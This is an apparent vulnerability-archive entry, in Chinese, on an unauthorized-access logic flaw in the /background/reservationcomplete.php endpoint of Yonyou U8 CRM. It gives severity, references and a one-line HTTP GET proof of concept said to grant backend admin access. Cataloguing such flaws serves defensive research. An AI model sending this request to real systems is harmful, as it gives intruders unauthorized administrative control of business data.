---
title: 用友U8 CRM /background/reservationcomplete.php 未授权访问漏洞
cve: ''
severity: 高危
type: 未授权访问
vendor: 用友
product: 用友U8 CRM
published: '2026-01-05'
poc: Public
language: http
source: https://gobysec.net/updates#Yonyou
biupoc_url: https://poc.biu.life/ti/RKd-UymxkDrIo7FTxlEA1vvJLVrm_qno0SEMODsQW_XKXgk0VKFv5aYYKGA4XCxt8iyE5xBcLkJ46uTpurPu1pHToJ2R2PLPt9t57uPRotYm8EaQ6K_1-rVu6lH06y7CmA
references:
- https://cn-sec.com/archives/2363384.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BCRM%E7%B3%BB%E7%BB%9Freservationcomplete.php%E5%AD%98%E5%9C%A8%E9%80%BB%E8%BE%91%E6%BC%8F%E6%B4%9E%E7%9B%B4%E6%8E%A5%E7%99%BB%E5%BD%95%E5%90%8E%E5%8F%B0.md
- https://github.com/adysec/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-CRM%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3reservationcomplete.php%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.huangque888.com/archives/46423.html
- https://www.cnblogs.com/fengzun/articles/18365219
---

# 用友U8 CRM /background/reservationcomplete.php 未授权访问漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/RKd-UymxkDrIo7FTxlEA1vvJLVrm_qno0SEMODsQW_XKXgk0VKFv5aYYKGA4XCxt8iyE5xBcLkJ46uTpurPu1pHToJ2R2PLPt9t57uPRotYm8EaQ6K_1-rVu6lH06y7CmA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：未授权访问
- **影响产品**：用友U8 CRM
- **收录日期**：2026-01-05
- **PoC 状态**：Public

## 描述

用友U8 CRM（Customer Relationship Management，客户关系管理）是由用友公司开发的一款软件，专门设计用于帮助企业管理与客户相关的业务活动。用友U8 CRM系统/background/reservationcomplete.php接口处存在逻辑漏洞，攻击者可通过该漏洞直接进去后台，获取后台权限。

## PoC

```http
GET /background/reservationcomplete.php?ID=1 HTTP/1.1
```

独立文件：[`pocs/2026/2026_用友u8-crm-background-reservationcomplete-php-未授权访问漏洞.http`](../../pocs/2026/2026_用友u8-crm-background-reservationcomplete-php-未授权访问漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Yonyou
- https://cn-sec.com/archives/2363384.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BCRM%E7%B3%BB%E7%BB%9Freservationcomplete.php%E5%AD%98%E5%9C%A8%E9%80%BB%E8%BE%91%E6%BC%8F%E6%B4%9E%E7%9B%B4%E6%8E%A5%E7%99%BB%E5%BD%95%E5%90%8E%E5%8F%B0.md
- https://github.com/adysec/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-CRM%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3reservationcomplete.php%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.huangque888.com/archives/46423.html
- https://www.cnblogs.com/fengzun/articles/18365219
